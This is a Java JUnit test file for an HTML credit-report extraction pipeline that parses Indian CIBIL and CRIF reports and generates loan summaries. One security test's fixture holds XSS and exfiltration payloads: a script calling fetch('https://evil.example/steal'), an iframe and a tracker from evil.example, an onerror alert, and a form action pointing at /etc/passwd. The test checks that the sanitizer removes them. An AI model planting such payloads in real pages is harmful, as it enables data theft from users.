package com.officeocr;

import static org.junit.jupiter.api.Assertions.*;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.when;

import com.officeocr.client.OcrServiceClient;
import com.officeocr.client.OcrServiceClient.EmbeddedImageOcrResult;
import com.officeocr.conflict.CandidateMergeService;
import com.officeocr.dto.InternalOcrDtos.CreditReportFactsDto;
import com.officeocr.dto.InternalOcrDtos.InternalDocumentResultDto;
import com.officeocr.dto.InternalOcrDtos.InternalJobResultDto;
import com.officeocr.dto.InternalOcrDtos.SemanticCandidateDto;
import com.officeocr.entity.ProcessingSession;
import com.officeocr.entity.SourceEvidence;
import com.officeocr.extraction.FieldMappingService;
import com.officeocr.html.HtmlDocumentExtractor;
import com.officeocr.service.DocumentValidationService;
import com.officeocr.service.ProcessingSessionService;
import com.officeocr.summary.SummaryGenerationService;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.List;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;

@SpringBootTest
class HtmlDocumentExtractionTests {

    @Autowired private HtmlDocumentExtractor htmlExtractor;
    @Autowired private DocumentValidationService validationService;
    @Autowired private ProcessingSessionService sessionService;
    @Autowired private FieldMappingService mappingService;
    @Autowired private CandidateMergeService mergeService;
    @Autowired private SummaryGenerationService summaryGenerationService;

    private static final String VALID_TINY_PNG_B64 =
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";

    private static final String GST_CHARSET = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ";

    private static String validGstin(String prefix14) {
        int total = 0;
        for (int i = 0; i < 14; i++) {
            int val = GST_CHARSET.indexOf(prefix14.charAt(i));
            int factor = (i % 2 == 0) ? 1 : 2;
            int prod = val * factor;
            total += (prod / 36) + (prod % 36);
        }
        return prefix14 + GST_CHARSET.charAt((36 - (total % 36)) % 36);
    }

    private SemanticCandidateDto cand(String semantic, String entity, String val, String docType, String docName) {
        return new SemanticCandidateDto(
                semantic, entity, val, val, 1,
                "Supporting text for " + semantic + " in " + docName,
                "EXACT_LABEL", 0.95, null, "test", List.of(10.0, 10.0, 100.0, 30.0),
                docType, null, semantic, null, 800, 1000, "MATCHED"
        );
    }

    @Test
    void commercialCibilHtmlNestedTablesRowspanColspanAndSummaryGeneration() {
        String html = """
                <!DOCTYPE html>
                <html><head><meta charset="UTF-8"><title>Commercial Credit Information Report</title></head>
                <body>
                  <h1>Commercial Credit Information Report</h1>
                  <h2>Report Header</h2>
                  <table>
                    <tr><th>Borrower Name</th><td colspan="3">ALPESH&nbsp;TRADERS</td></tr>
                    <tr><td>CIBIL MSME Rank</td><td>CMR-4</td><td>Report Order Date</td><td>15/03/2026</td></tr>
                    <tr><td>Report No</td><td colspan="3">WCR-2026-9901</td></tr>
                  </table>
                  <h2>Credit Facility Details</h2>
                  <table>
                    <tr><th rowspan="2">Account No</th><th rowspan="2">Status</th><th colspan="2">Balances</th></tr>
                    <tr><th>Current Balance</th><th>Overdue Amount</th></tr>
                    <tr><td>LN-101</td><td>Open</td><td>₹12,00,000</td><td>Rs.25,000/-</td></tr>
                    <tr><td>LN-101</td><td>Open</td><td>₹12,00,000</td><td>Rs.25,000/-</td></tr>
                    <tr><td>Account No</td><td>Status</td><td>Current Balance</td><td>Overdue Amount</td></tr>
                    <tr><td>LN-102</td><td>Active</td><td>11,07,818</td><td>0</td></tr>
                    <tr><td>LN-103</td><td>Closed</td><td>0.00</td><td>0</td></tr>
                    <tr><td>Total</td><td></td><td>23,07,818</td><td>25,000</td></tr>
                  </table>
                  <p>Payment History: 000 000 000 000</p>
                  <p>Max DPD: 45</p>
                  <p>Nested wrapper: <table><tr><td>Note</td><td>Verified INR</td></tr></table></p>
                </body></html>
                """;

        var outcome = htmlExtractor.processHtmlDocument(
                "doc-c1", "CIBIL_ALPESH.HTML", html.getBytes(StandardCharsets.UTF_8), "hash-c1", null
        );
        assertEquals(HtmlDocumentExtractor.METHOD_DIRECT, outcome.extractionMethod());
        assertEquals("COMMERCIAL_CIBIL", outcome.resultDto().documentType());
        assertTrue(outcome.resultDto().processingDurationMs() >= 0);

        CreditReportFactsDto facts = outcome.resultDto().creditReportFacts().get(0);
        assertEquals("CMR-4", facts.scoreOrRank());
        assertEquals("15/03/2026", facts.reportDate());
        assertEquals("WCR-2026-9901", facts.reportReference());
        assertEquals(3, facts.totalAccounts());
        assertEquals(2, facts.activeAccounts());
        assertEquals(1, facts.closedAccounts());
        assertEquals("2307818", facts.outstandingAmount());
        assertEquals("25000", facts.currentOverdue());
        assertEquals(45, facts.maxDpd());
        assertTrue(Boolean.TRUE.equals(facts.historicalOverdueDetected()));

        // Evidence must NOT invent page numbers or bounding boxes for HTML DOM parse
        SemanticCandidateDto rankCand = outcome.resultDto().candidates().stream()
                .filter(c -> "COMM_CIBIL_RANK".equals(c.semanticField())).findFirst().orElseThrow();
        assertNull(rankCand.pageNumber());
        assertNull(rankCand.boundingBox());
        assertEquals("hash-c1", rankCand.documentHash());
        assertNotNull(rankCand.domPath());
        assertNotNull(rankCand.tableIndex());
        assertEquals("Report Header", rankCand.sectionHeading());
    }

    @Test
    void personalCibilHtmlAndCrifHtmlHtmExtensionsAndCurrencyFormats() {
        String persCibil = """
                <html><head><title>CIBIL Consumer Credit Information Report</title></head><body>
                  <h2>Consumer Profile</h2>
                  <table>
                    <tr><td>Consumer Name</td><td>ROHAN KUMAR SHAH</td></tr>
                    <tr><td>PAN</td><td>AAAPA1234A</td></tr>
                    <tr><td>Date of Birth</td><td>10/05/1984</td></tr>
                    <tr><td>Report Date &amp; Time</td><td>12-12-2026 10:45:22 AM IST</td></tr>
                    <tr><td>Order No</td><td>ORD-88210</td></tr>
                    <tr><td>CIBIL TransUnion Score</td><td>786</td></tr>
                    <tr><td>Total Accounts</td><td>4</td></tr>
                    <tr><td>Open Accounts</td><td>2</td></tr>
                    <tr><td>Total Current Balance</td><td>Rs.71,86,379/-</td></tr>
                    <tr><td>Current Overdue</td><td>0</td></tr>
                  </table>
                  <p>No overdue reported at present and in the past.</p>
                </body></html>
                """;
        var pRes = htmlExtractor.processHtmlDocument(
                "doc-pc", "cibil_rohan.htm", persCibil.getBytes(StandardCharsets.UTF_8), "hash-pc", null
        );
        assertEquals("PERSONAL_CIBIL", pRes.resultDto().documentType());
        var pcDate = pRes.resultDto().candidates().stream().filter(c -> "PERS_CIBIL_DATE".equals(c.semanticField())).findFirst().orElseThrow();
        assertEquals("12/12/2026", pcDate.value());
        assertEquals("786", pRes.resultDto().creditReportFacts().get(0).scoreOrRank());
        assertEquals("ORD-88210", pRes.resultDto().creditReportFacts().get(0).reportReference());
        assertTrue(Boolean.TRUE.equals(pRes.resultDto().creditReportFacts().get(0).historicalOverdueVerifiedAbsent()));

        String commCrif = """
                <html><head><title>CRIF High Mark Commercial Credit Report</title></head><body>
                  <h2>Commercial Summary</h2>
                  <table>
                    <tr><td>Company Name</td><td>SYNTHETIC AGRO FOODS</td></tr>
                    <tr><td>Date of Issue</td><td>14/02/2026</td></tr>
                    <tr><td>Ref No</td><td>CHM-2026-5541</td></tr>
                    <tr><td>CRIF HM Score</td><td>732</td></tr>
                    <tr><td>Total Accounts</td><td>2</td></tr>
                    <tr><td>Active Accounts</td><td>1</td></tr>
                    <tr><td>Total Outstanding</td><td>23,00,000.00</td></tr>
                    <tr><td>Current Overdue</td><td>0</td></tr>
                  </table>
                </body></html>
                """;
        var crRes = htmlExtractor.processHtmlDocument(
                "doc-cr", "crif_comm.html", commCrif.getBytes(StandardCharsets.UTF_8), "hash-cr", null
        );
        assertEquals("COMMERCIAL_CRIF", crRes.resultDto().documentType());
        assertEquals("732", crRes.resultDto().creditReportFacts().get(0).scoreOrRank());
        assertEquals("CHM-2026-5541", crRes.resultDto().creditReportFacts().get(0).reportReference());
        assertNull(crRes.resultDto().creditReportFacts().get(0).historicalOverdueVerifiedAbsent());
        assertNull(crRes.resultDto().creditReportFacts().get(0).historicalOverdueDetected());
    }

    @Test
    void malformedHtmlUnicodeSecurityGuardsAndEmbeddedImageOcrWork() {
        String malicious = """
                <html><head><title>CIBIL Consumer Credit Information Report</title>
                <script>alert('XSS'); fetch('https://evil.example/steal');</script>
                <link rel="stylesheet" href="https://evil.example/x.css">
                </head><body>
                  <iframe src="https://evil.example/frame"></iframe>
                  <form action="file:///etc/passwd"></form>
                  <img src="https://evil.example/tracker.png" onerror="alert(1)">
                  <p>ગુજરાતી हिंदी Consumer Name: ROHAN SHAH
                  <table><tr><td>Consumer Name<td>ROHAN SHAH<tr><td>CIBIL Score<td><!-- unclosed -->
                </body></html>
                """;
        var malRes = htmlExtractor.processHtmlDocument(
                "doc-mal", "malicious.html", malicious.getBytes(StandardCharsets.UTF_8), "hash-mal", null
        );
        assertEquals("REVIEW_REQUIRED", malRes.validationStatus());
        assertFalse(malRes.sanitizedPreview().contains("<script>"));
        assertFalse(malRes.sanitizedPreview().contains("<iframe>"));
        assertTrue(malRes.sanitizedPreview().contains("ગુજરાતી"));
        assertTrue(malRes.sanitizedPreview().contains("हिंदी"));
        assertTrue(malRes.warnings().stream().anyMatch(w -> w.contains("<script>")));
        assertTrue(malRes.warnings().stream().anyMatch(w -> w.contains("External resource")));

        // Binary disguised as HTML rejected
        byte[] fakePdf = "%PDF-1.7\n1 0 obj".getBytes(StandardCharsets.US_ASCII);
        assertThrows(IllegalArgumentException.class, () -> validationService.validateSignature(".html", fakePdf, "fake.html"));
        // Uppercase .HTML & .htm extensions allowed
        assertEquals(".html", validationService.validateExtension("REPORT.HTML"));
        assertEquals(".htm", validationService.validateExtension("report.HTM"));

        // Oversized HTML rejected
        HtmlDocumentExtractor tinyExtractor = new HtmlDocumentExtractor(50, new com.officeocr.extraction.FieldNormalizationService(),
                new com.officeocr.summary.IndianCurrencyFormatter());
        assertThrows(IllegalArgumentException.class, () ->
                tinyExtractor.parseHtmlDocument(("<html><body>" + "x".repeat(200) + "</body></html>").getBytes(StandardCharsets.UTF_8), "big.html"));

        // Embedded valid base64 PNG triggers targeted OCR fallback only when score is missing in DOM
        String embeddedHtml = "<html><head><title>CIBIL Consumer Credit Information Report</title></head><body>"
                + "<table><tr><td>Consumer Name</td><td>ROHAN SHAH</td></tr><tr><td>Report Date</td><td>10/12/2026</td></tr></table>"
                + "<img src=\"data:image/png;base64," + VALID_TINY_PNG_B64 + "\" alt=\"score\"></body></html>";
        OcrServiceClient mockClient = mock(OcrServiceClient.class);
        when(mockClient.ocrImageBytes(anyString(), any(byte[].class)))
                .thenReturn(new EmbeddedImageOcrResult("embedded_0.png", "CIBIL Score: 774", 0.94, "tesseract", null));
        var embRes = htmlExtractor.processHtmlDocument(
                "doc-emb", "embedded_score.html", embeddedHtml.getBytes(StandardCharsets.UTF_8), "hash-emb", mockClient
        );
        assertEquals(HtmlDocumentExtractor.METHOD_EMBEDDED_OCR, embRes.extractionMethod());
        assertEquals("774", embRes.resultDto().creditReportFacts().get(0).scoreOrRank());
    }

    @Test
    void mixedSessionPipelineDuplicatePdfHtmlAndConsecutiveClientsIsolation() {
        String gstin = validGstin("24AAAPA1234A1Z");
        String commCibilHtml = """
                <html><head><title>Commercial Credit Information Report</title></head><body>
                  <table>
                    <tr><td>Borrower Name</td><td>MIXED AGRO FOODS</td></tr>
                    <tr><td>CIBIL MSME Rank</td><td>CMR-5</td></tr>
                    <tr><td>Report Order Date</td><td>10/02/2026</td></tr>
                    <tr><td>Report No</td><td>CC-DUP-100</td></tr>
                    <tr><td>Total Credit Facilities</td><td>2</td></tr>
                    <tr><td>Open Accounts</td><td>1</td></tr>
                    <tr><td>Total Outstanding</td><td>Rs.12,50,000/-</td></tr>
                    <tr><td>Current Overdue</td><td>0</td></tr>
                  </table>
                  <p>No overdue reported at present and in the past.</p>
                </body></html>
                """;
        var htmlDoc = htmlExtractor.processHtmlDocument(
                "h1", "COMM_CIBIL.HTML", commCibilHtml.getBytes(StandardCharsets.UTF_8), "sha-html-1", null
        ).resultDto();

        // Duplicate PDF of the EXACT same report (same bureau, scope, ref CC-DUP-100, date 10/02/2026, score CMR-5)
        var dupPdfFacts = new CreditReportFactsDto(
                "CIBIL", "COMMERCIAL", "MIXED AGRO FOODS", null, null, "10/02/2026", "CC-DUP-100", "CMR-5",
                2, 1, 1, 0, null, null, null, null, "12,50,000", "0", null, true, false,
                0, 0, 0, 0, null, null, null, "INR", "REPORT_SUMMARY_TABLE", List.of(), List.of(), List.of(), "COMM_CIBIL.pdf", List.of(1)
        );
        var pdfDupDoc = new InternalDocumentResultDto(
                "p1", "COMM_CIBIL.pdf", "COMMERCIAL_CIBIL", 1, 1, 0, 200, "pypdf", 5.0,
                List.of(cand("COMM_CIBIL_RANK", "FIRM", "CMR-5", "COMMERCIAL_CIBIL", "COMM_CIBIL.pdf")),
                List.of(), List.of(dupPdfFacts), List.of(), List.of(), List.of()
        );
        var gstDoc = new InternalDocumentResultDto(
                "g1", "GST.pdf", "GST_CERTIFICATE", 1, 1, 0, 200, "pypdf", 3.0,
                List.of(cand("FIRM_NAME", "FIRM", "MIXED AGRO FOODS", "GST_CERTIFICATE", "GST.pdf"),
                        cand("FIRM_GSTIN", "FIRM", gstin, "GST_CERTIFICATE", "GST.pdf")),
                List.of(), List.of(), List.of(), List.of(), List.of()
        );
        var panDoc = new InternalDocumentResultDto(
                "pan1", "PAN.pdf", "PAN_CARD", 1, 1, 0, 150, "pypdf", 2.0,
                List.of(cand("PROP_NAME", "PROPRIETOR", "ROHAN KUMAR SHAH", "PAN_CARD", "PAN.pdf"),
                        cand("PROP_PAN", "PROPRIETOR", "AAAPA1234A", "PAN_CARD", "PAN.pdf"),
                        cand("PROP_DOB", "PROPRIETOR", "10/05/1984", "PAN_CARD", "PAN.pdf")),
                List.of(), List.of(), List.of(), List.of(), List.of()
        );
        // Conflicting personal report belonging to another family member must be excluded
        String wrongPersHtml = """
                <html><head><title>CIBIL Consumer Credit Information Report</title></head><body>
                  <table>
                    <tr><td>Consumer Name</td><td>SEEMA SHAH</td></tr>
                    <tr><td>PAN</td><td>ZZZZZ9999Z</td></tr>
                    <tr><td>Report Date &amp; Time</td><td>12/12/2026 09:00 AM</td></tr>
                    <tr><td>Order No</td><td>ORD-999</td></tr>
                    <tr><td>CIBIL Score</td><td>815</td></tr>
                  </table>
                </body></html>
                """;
        var wrongPersDoc = htmlExtractor.processHtmlDocument(
                "h2", "CIBIL_SEEMA.html", wrongPersHtml.getBytes(StandardCharsets.UTF_8), "sha-html-2", null
        ).resultDto();

        ProcessingSession s1 = sessionService.createSession().session();
        mappingService.mapResults(s1, new InternalJobResultDto("j-mix", "COMPLETED",
                List.of(gstDoc, panDoc, htmlDoc, pdfDupDoc, wrongPersDoc), List.of()));
        mergeService.mergeAndDetectConflicts(s1);
        summaryGenerationService.generateAllSummaries(s1);

        assertEquals(56, s1.getFields().size());
        assertEquals("DISABLED", s1.getFields().get("BRNAME'").getStatus());
        assertNull(s1.getFields().get("BRNAME'").getValue());
        assertEquals("CMR-5", s1.getFields().get("FCCIBIL'").getValue());
        assertEquals("10-02-2026", s1.getFields().get("FCDATE'").getValue());
        String fcbrief = s1.getFields().get("FCBRIEF'").getValue();
        assertNotNull(fcbrief);
        assertTrue(fcbrief.contains("Having CIBIL MSME Rank of CMR 5 as per CIBIL Report dated 10/02/2026 vide report no. CC-DUP-100."));
        assertTrue(fcbrief.contains("There is a total of -02- accounts reported in the CIBIL out of which -01- account is in open status, total current outstanding balance of Rs.12,50,000/-."));
        assertTrue(fcbrief.contains("No overdue reported at present and in the past."));
        // Excluded third-party SEEMA SHAH report
        assertEquals("MISSING_DATA", s1.getFields().get("PCIBILBRIEF'").getStatus());
        assertNull(s1.getFields().get("PCIBILBRIEF'").getValue());

        // Consecutive second client must have ZERO bleed from MIXED AGRO FOODS
        ProcessingSession s2 = sessionService.createSession().session();
        String c2Html = """
                <html><head><title>Commercial Credit Information Report</title></head><body>
                  <table>
                    <tr><td>Borrower Name</td><td>OMEGA POLYMERS</td></tr>
                    <tr><td>CIBIL MSME Rank</td><td>CMR-2</td></tr>
                    <tr><td>Report Order Date</td><td>18/03/2026</td></tr>
                    <tr><td>Report No</td><td>CC-OMG-777</td></tr>
                    <tr><td>Total Credit Facilities</td><td>1</td></tr>
                    <tr><td>Open Accounts</td><td>1</td></tr>
                    <tr><td>Total Outstanding</td><td>Rs.5,00,000/-</td></tr>
                  </table>
                </body></html>
                """;
        var c2Doc = htmlExtractor.processHtmlDocument(
                "h3", "CIBIL_OMEGA.html", c2Html.getBytes(StandardCharsets.UTF_8), "sha-html-3", null
        ).resultDto();
        mappingService.mapResults(s2, new InternalJobResultDto("j-c2", "COMPLETED", List.of(c2Doc), List.of()));
        mergeService.mergeAndDetectConflicts(s2);
        summaryGenerationService.generateAllSummaries(s2);

        String c2Brief = s2.getFields().get("FCBRIEF'").getValue();
        assertNotNull(c2Brief);
        assertTrue(c2Brief.contains("CMR 2") && c2Brief.contains("CC-OMG-777") && c2Brief.contains("Rs.5,00,000/-"));
        assertFalse(c2Brief.contains("CC-DUP-100") || c2Brief.contains("12,50,000") || c2Brief.contains("MIXED"));
    }

    @Test
    void htmlEvidenceFieldsPropagateIntoSourceEvidence() {
        String html = """
                <html><head><title>Commercial Credit Information Report</title></head><body>
                  <h2>CIBIL Header</h2>
                  <table><tr><td>Borrower Name</td><td>TRACE FIRM</td></tr><tr><td>CIBIL MSME Rank</td><td>CMR-3</td></tr></table>
                </body></html>
                """;
        var doc = htmlExtractor.processHtmlDocument("ht1", "trace.html", html.getBytes(StandardCharsets.UTF_8), "sha-trace", null).resultDto();
        ProcessingSession s = sessionService.createSession().session();
        mappingService.mapResults(s, new InternalJobResultDto("j-trace", "COMPLETED", List.of(doc), List.of()));
        mergeService.mergeAndDetectConflicts(s);
        SourceEvidence ev = s.getFields().get("FCCIBIL'").getCandidates().get(0).getEvidence();
        assertEquals("HTML_DIRECT_PARSE", ev.extractionMethod());
        assertEquals("sha-trace", ev.documentHash());
        assertEquals("CIBIL Header", ev.sectionHeading());
        assertNotNull(ev.domPath());
        assertEquals(0, ev.tableIndex());
        assertNull(ev.pageNumber());
        assertNull(ev.boundingBox());
    }
}

